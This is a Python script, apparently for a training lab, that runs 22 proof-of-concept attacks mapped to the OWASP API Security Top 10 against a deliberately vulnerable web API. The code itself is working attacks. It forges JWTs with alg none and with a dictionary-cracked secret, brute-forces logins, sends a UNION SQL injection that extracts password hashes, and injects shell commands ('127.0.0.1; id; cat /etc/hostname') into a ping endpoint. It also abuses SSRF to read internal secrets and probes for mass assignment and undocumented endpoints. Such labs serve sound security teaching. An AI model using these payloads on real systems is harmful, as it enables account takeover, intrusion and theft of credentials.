
import base64
import json
import re
import secrets
import time
from dataclasses import dataclass
from pathlib import Path
from typing import Callable, List, Optional, Tuple

import jwt
import requests

WORDLISTS = Path(__file__).parent / "wordlists"
ALICE = ("alice", "Alice!2026")  # contul "atacatorului" - un utilizator obișnuit, legitim
ALICE_ID, BOB_ID, ADMIN_ID = 1, 2, 3


def load_wordlist(name: str) -> List[str]:
    return [l.strip() for l in (WORDLISTS / name).read_text(encoding="utf-8").splitlines() if l.strip()]


def short(obj, n: int = 160) -> str:
    s = obj if isinstance(obj, str) else json.dumps(obj, ensure_ascii=False)
    return s if len(s) <= n else s[:n] + "..."


def b64url(data: dict) -> str:
    return base64.urlsafe_b64encode(json.dumps(data, separators=(",", ":")).encode()).rstrip(b"=").decode()


class Target:
    def __init__(self, name: str, base_url: str):
        self.name = name
        self.base = base_url.rstrip("/")
        self.s = requests.Session()
        self._alice_token: Optional[str] = None

    def req(self, method: str, path: str, token: Optional[str] = None, headers=None, **kw) -> requests.Response:
        h = dict(headers or {})
        if token:
            h["Authorization"] = f"Bearer {token}"
        kw.setdefault("timeout", 30)
        try:
            return self.s.request(method, self.base + path, headers=h, **kw)
        except requests.ConnectionError:
            # serverul închide conexiunea keep-alive după un 500 => reîncercăm o dată pe una nouă
            self.s.close()
            return self.s.request(method, self.base + path, headers=h, **kw)

    def get(self, path, token=None, **kw):
        return self.req("GET", path, token, **kw)

    def post(self, path, token=None, **kw):
        return self.req("POST", path, token, **kw)

    def login(self, username: str, password: str) -> requests.Response:
        return self.post("/api/v2/auth/login", json={"username": username, "password": password})

    def alice(self) -> str:
        if not self._alice_token:
            r = self.login(*ALICE)
            r.raise_for_status()
            self._alice_token = r.json()["access_token"]
        return self._alice_token

    def new_user(self, **extra) -> Tuple[str, str, requests.Response]:
        username = "lab_" + secrets.token_hex(4)
        password = "Lab-Passw0rd-" + secrets.token_hex(3)
        r = self.post("/api/v2/auth/register", json={"username": username, "password": password, **extra})
        return username, password, r


@dataclass
class PoC:
    id: str
    owasp: str
    title: str
    func: Callable[[Target], Tuple[bool, str]]


POCS: List[PoC] = []


def poc(id: str, owasp: str, title: str):
    def deco(f):
        POCS.append(PoC(id, owasp, title, f))
        return f

    return deco


# ===========================================================================
# API1:2023 - Broken Object Level Authorization (BOLA)
# ===========================================================================


@poc("01", "API1 BOLA", "Alice citește comenzile lui Bob (/users/2/orders)")
def bola_orders(t: Target):
    tok = t.alice()
    own = t.get(f"/api/v2/users/{ALICE_ID}/orders", tok)
    r = t.get(f"/api/v2/users/{BOB_ID}/orders", tok)
    if r.status_code == 200 and isinstance(r.json(), list) and r.json():
        o = r.json()[0]
        return True, (
            f"cu token-ul lui alice: GET /users/{BOB_ID}/orders -> 200, comanda lui Bob: "
            f"{o.get('product')} {o.get('amount')} lei, adresa '{o.get('shipping_address')}'"
        )
    return False, f"propriile comenzi -> {own.status_code}; comenzile lui Bob -> HTTP {r.status_code} {short(r.text, 80)}"


# ===========================================================================
# API2:2023 - Broken Authentication
# ===========================================================================


@poc("02", "API2 Auth", "JWT cu \"alg\": \"none\" (token nesemnat, falsificat ca admin)")
def jwt_alg_none(t: Target):
    forged = b64url({"alg": "none", "typ": "JWT"}) + "." + b64url({"sub": str(ADMIN_ID), "username": "admin", "role": "admin"}) + "."
    r = t.get("/api/v2/admin/users", forged)
    if r.status_code == 200:
        return True, f"token fără semnătură acceptat -> /admin/users 200, {len(r.json())} utilizatori listați"
    return False, f"token respins: HTTP {r.status_code} {short(r.text, 60)}"


@poc("03", "API2 Auth", "Secret JWT slab spart offline cu dicționar + token admin falsificat")
def jwt_weak_secret(t: Target):
    tok = t.alice()
    candidates = load_wordlist("jwt-secrets.txt")
    start = time.time()
    for i, cand in enumerate(candidates, 1):
        try:
            jwt.decode(tok, cand, algorithms=["HS256"], options={"verify_exp": False, "verify_iss": False, "verify_aud": False})
        except jwt.InvalidSignatureError:
            continue
        except jwt.PyJWTError:
            continue
        forged = jwt.encode({"sub": str(ADMIN_ID), "username": "admin", "role": "admin"}, cand, algorithm="HS256")
        r = t.get("/api/v2/admin/users", forged)
        return r.status_code == 200, (
            f"secret găsit '{cand}' după {i} încercări în {time.time() - start:.2f}s; "
            f"token admin falsificat -> /admin/users HTTP {r.status_code}"
        )
    return False, f"niciunul din cele {len(candidates)} secrete din dicționar nu se potrivește"


@poc("04", "API2 Auth", "Token fără expirare (lipsește claim-ul exp)")
def jwt_no_exp(t: Target):
    claims = jwt.decode(t.alice(), options={"verify_signature": False})
    if "exp" not in claims:
        return True, f"claims: {short(claims, 100)} -> token valabil pentru totdeauna"
    return False, f"exp prezent, token valabil {int(claims['exp'] - claims.get('iat', time.time()))}s"


@poc("05", "API2 Auth", "Brute force pe /auth/login (fără rate limiting)")
def login_bruteforce(t: Target):
    words = load_wordlist("passwords.txt")
    for i, pw in enumerate(words, 1):
        r = t.login("bob", pw)
        if r.status_code == 200:
            return True, f"parola lui bob găsită: '{pw}' după {i} încercări, niciun blocaj"
        if r.status_code == 429:
            return False, f"blocat cu HTTP 429 după {i} încercări"
    return False, f"parola nu a fost găsită în {len(words)} încercări"


@poc("06", "API2 Auth", "Enumerare utilizatori prin mesajele de eroare la login")
def user_enumeration(t: Target):
    a = t.login("utilizator_inexistent_" + secrets.token_hex(3), "x")
    b = t.login("admin", "parola-gresita")
    if a.text != b.text:
        return True, f"user inexistent -> {short(a.json().get('detail'), 40)!r}; user existent -> {short(b.json().get('detail'), 40)!r}"
    return False, f"răspuns identic: {short(a.text, 60)}"


@poc("07", "API2 Auth", "API key de admin expus în codul frontend (/static/config.js)")
def leaked_api_key(t: Target):
    r = t.get("/static/config.js")
    m = re.search(r'adminApiKey:\s*"([^"]+)"', r.text) if r.status_code == 200 else None
    if not m:
        return False, f"/static/config.js -> HTTP {r.status_code}"
    key = m.group(1)
    r2 = t.get("/api/v2/admin/users", headers={"X-API-Key": key})
    return r2.status_code == 200, f"cheie găsită '{key}' -> X-API-Key pe /admin/users: HTTP {r2.status_code}"


# ===========================================================================
# API3:2023 - Broken Object Property Level Authorization (BOPLA)
# ===========================================================================


@poc("08", "API3 BOPLA", "Mass assignment: înregistrare cu \"role\": \"admin\"")
def mass_assignment(t: Target):
    username, password, r = t.new_user(role="admin", balance=1000000)
    if r.status_code not in (200, 201):
        return False, f"register cu câmpuri în plus -> HTTP {r.status_code} {short(r.text, 90)}"
    tok = t.login(username, password).json().get("access_token")
    me = t.get("/api/v2/users/me", tok).json()
    adm = t.get("/api/v2/admin/users", tok)
    if me.get("role") == "admin":
        return True, f"cont nou '{username}': role={me.get('role')}, balance={me.get('balance')}; /admin/users -> HTTP {adm.status_code}"
    return False, f"câmpurile în plus au fost ignorate: role={me.get('role')}"


@poc("09", "API3 BOPLA", "Expunere excesivă de date: profilul conține password_hash, api_key")
def excessive_exposure(t: Target):
    r = t.get(f"/api/v2/users/{BOB_ID}", t.alice())
    data = r.json() if r.status_code == 200 else {}
    leaked = [k for k in ("password_hash", "api_key", "phone", "email", "balance") if k in data]
    if "password_hash" in leaked or "api_key" in leaked:
        return True, f"alice vede la bob câmpurile: {leaked}; password_hash={data.get('password_hash')} (MD5 nesalvat)"
    return False, f"HTTP {r.status_code}, câmpuri returnate: {sorted(data.keys())}"


# ===========================================================================
# API4:2023 - Unrestricted Resource Consumption
# ===========================================================================


@poc("10", "API4 Resurse", "Paginare fără limită: /products?limit=1000000")
def no_pagination_limit(t: Target):
    start = time.time()
    r = t.get("/api/v2/products?limit=1000000")
    dt = time.time() - start
    if r.status_code == 200 and r.json().get("count", 0) > 1000:
        return True, f"{r.json()['count']} produse într-un singur răspuns, {len(r.content) / 1024 / 1024:.1f} MB, {dt:.2f}s"
    return False, f"HTTP {r.status_code} {short(r.text, 80)}"


@poc("11", "API4 Resurse", "GraphQL: query adânc (users→orders→owner→orders…)")
def graphql_depth(t: Target):
    depth = 9
    inner = "id"
    for _ in range(depth):
        inner = f"orders {{ id owner {{ id {inner} }} }}"
    q = f"{{ users {{ id {inner} }} }}"
    start = time.time()
    r = t.post("/graphql", json={"query": q}, timeout=120)
    dt = time.time() - start
    body = r.json() if r.headers.get("content-type", "").startswith("application/json") else {}
    if r.status_code == 200 and body.get("data") and not body.get("errors"):
        return True, f"query de adâncime {depth * 2 + 1} executat: {len(r.content) / 1024:.0f} KB răspuns, {dt:.2f}s server-time (crește exponențial)"
    msg = (body.get("errors") or [{}])[0].get("message", r.text)
    return False, f"respins: {short(msg, 90)}"


# ===========================================================================
# API5:2023 - Broken Function Level Authorization (BFLA)
# ===========================================================================


@poc("12", "API5 BFLA", "User obișnuit apelează endpoint de admin (/admin/users/export)")
def bfla_export(t: Target):
    tok = t.alice()
    checked = t.get("/api/v2/admin/users", tok)
    r = t.get("/api/v2/admin/users/export", tok)
    if r.status_code == 200:
        return True, f"/admin/users -> {checked.status_code} (verificat), dar /admin/users/export -> 200: {r.json().get('exported')} conturi exportate"
    return False, f"/admin/users -> {checked.status_code}, /admin/users/export -> {r.status_code}"


# ===========================================================================
# API6:2023 - Unrestricted Access to Sensitive Business Flows
# ===========================================================================


@poc("13", "API6 Business", "Cupon WELCOME10 folosit de 5 ori de același cont")
def coupon_abuse(t: Target):
    username, password, r = t.new_user()
    if r.status_code not in (200, 201):
        return False, f"nu am putut crea cont de test: {r.status_code}"
    tok = t.login(username, password).json()["access_token"]
    codes = [t.post("/api/v2/coupons/redeem", tok, json={"code": "WELCOME10"}).status_code for _ in range(5)]
    balance = t.get("/api/v2/users/me", tok).json().get("balance")
    if codes.count(200) > 1:
        return True, f"răspunsuri {codes} -> sold final {balance} (ar trebui 10)"
    return False, f"răspunsuri {codes} -> sold final {balance}"


# ===========================================================================
# API7:2023 - Server Side Request Forgery (SSRF)
# ===========================================================================


@poc("14", "API7 SSRF", "fetch-url către http://127.0.0.1:8000/internal/admin-secrets")
def ssrf_internal(t: Target):
    direct = t.get("/internal/admin-secrets")
    r = t.post("/api/v2/tools/fetch-url", t.alice(), json={"url": "http://127.0.0.1:8000/internal/admin-secrets"})
    if r.status_code == 200 and "cloud_secret_key" in r.json().get("body", ""):
        return True, f"acces direct -> {direct.status_code}, prin SSRF -> {short(r.json()['body'], 110)}"
    return False, f"acces direct -> {direct.status_code}, prin SSRF -> HTTP {r.status_code} {short(r.text, 60)}"


# ===========================================================================
# Injection (în Top 10 API 2023 intră la API8/API10; separat în OWASP Top 10 - A03)
# ===========================================================================


@poc("15", "Injection", "SQL injection în /products/search?q= (UNION → hash-uri parole)")
def sql_injection(t: Target):
    payload = "zzz' UNION SELECT id, username, password_hash FROM users--"
    r = t.get("/api/v2/products/search", params={"q": payload})
    items = r.json().get("items", []) if r.status_code == 200 else []
    dumped = [f"{i['name']}:{i['price']}" for i in items if i.get("name") in ("alice", "bob", "admin")]
    if dumped:
        return True, f"q={payload!r} -> {dumped}"
    return False, f"HTTP {r.status_code}, {len(items)} rezultate, niciun utilizator extras"


@poc("16", "Injection", "Command injection în /tools/ping (\"127.0.0.1; id\")")
def command_injection(t: Target):
    r = t.post("/api/v2/tools/ping", t.alice(), json={"host": "127.0.0.1; id; cat /etc/hostname"})
    out = r.json().get("output", "") if r.status_code == 200 else ""
    m = re.search(r"uid=\d+\([^)]*\)", out)
    if m:
        return True, f"comandă executată pe server: {m.group(0)}"
    return False, f"HTTP {r.status_code} {short(r.text, 80)}"


# ===========================================================================
# API8:2023 - Security Misconfiguration
# ===========================================================================


@poc("17", "API8 Config", "CORS permisiv: Origin arbitrar reflectat + credentials")
def cors_reflection(t: Target):
    evil = "https://evil.example"
    r = t.get("/api/v2/users/me", t.alice(), headers={"Origin": evil})
    acao = r.headers.get("access-control-allow-origin")
    acac = r.headers.get("access-control-allow-credentials")
    if acao in (evil, "*") and (acac == "true" or acao == "*"):
        return True, f"Access-Control-Allow-Origin: {acao}, Allow-Credentials: {acac}"
    return False, f"Access-Control-Allow-Origin: {acao}"


@poc("18", "API8 Config", "Mesaje de eroare detaliate (stack trace + SQL)")
def verbose_errors(t: Target):
    r = t.get("/api/v2/products/search", params={"q": "'"})
    body = r.text
    if r.status_code >= 500 and ("traceback" in body.lower() or "query:" in body):
        j = r.json()
        return True, f"HTTP {r.status_code}: {short(j.get('error'), 110)} | python {j.get('python', '')[:7]}"
    return False, f"HTTP {r.status_code} {short(body, 80)}"


@poc("19", "API8 Config", "Lipsă header-e de securitate / fingerprinting server")
def security_headers(t: Target):
    r = t.get("/api/v2/products?limit=1")
    want = ["x-content-type-options", "strict-transport-security", "cache-control"]
    missing = [h for h in want if h not in r.headers]
    leaks = {h: r.headers[h] for h in ("server", "x-powered-by") if h in r.headers}
    if missing or leaks:
        return True, f"lipsesc: {missing}; dezvăluie: {leaks}"
    return False, "toate header-ele prezente, fără fingerprinting"


@poc("20", "API8 Config", "Introspecție GraphQL activă (schema completă expusă)")
def graphql_introspection(t: Target):
    r = t.post("/graphql", json={"query": "{ __schema { types { name } } }"})
    data = (r.json() or {}).get("data") if r.status_code == 200 else None
    if data and data.get("__schema"):
        names = [x["name"] for x in data["__schema"]["types"] if not x["name"].startswith("__")][:6]
        return True, f"tipuri expuse: {names}"
    return False, f"HTTP {r.status_code} {short(r.text, 80)}"


# ===========================================================================
# API9:2023 - Improper Inventory Management
# ===========================================================================


@poc("21", "API9 Inventar", "Versiune veche /api/v1 uitată activă, fără autentificare")
def legacy_v1(t: Target):
    r = t.get(f"/api/v1/users/{BOB_ID}")
    if r.status_code == 200 and "password_hash" in r.text:
        return True, f"GET /api/v1/users/{BOB_ID} fără token -> 200, {short(r.json(), 100)}"
    return False, f"GET /api/v1/users/{BOB_ID} -> HTTP {r.status_code} {short(r.text, 60)}"


@poc("22", "API9 Inventar", "Endpoint nedocumentat descoperit prin wordlist (shadow API)")
def shadow_endpoints(t: Target):
    spec_paths = set(t.get("/openapi.json").json().get("paths", {}).keys())
    found = []
    for path in load_wordlist("api-paths.txt"):
        r = t.get(path)
        if r.status_code == 200 and path not in spec_paths:
            found.append((path, r))
    if found:
        path, r = found[0]
        extra = ""
        if r.headers.get("content-type", "").startswith("application/json") and "jwt_secret" in r.text:
            extra = f" -> jwt_secret='{r.json()['jwt_secret']}'"
        return True, f"nedocumentate în OpenAPI: {[p for p, _ in found]}{extra}"
    return False, "niciun endpoint nedocumentat găsit"
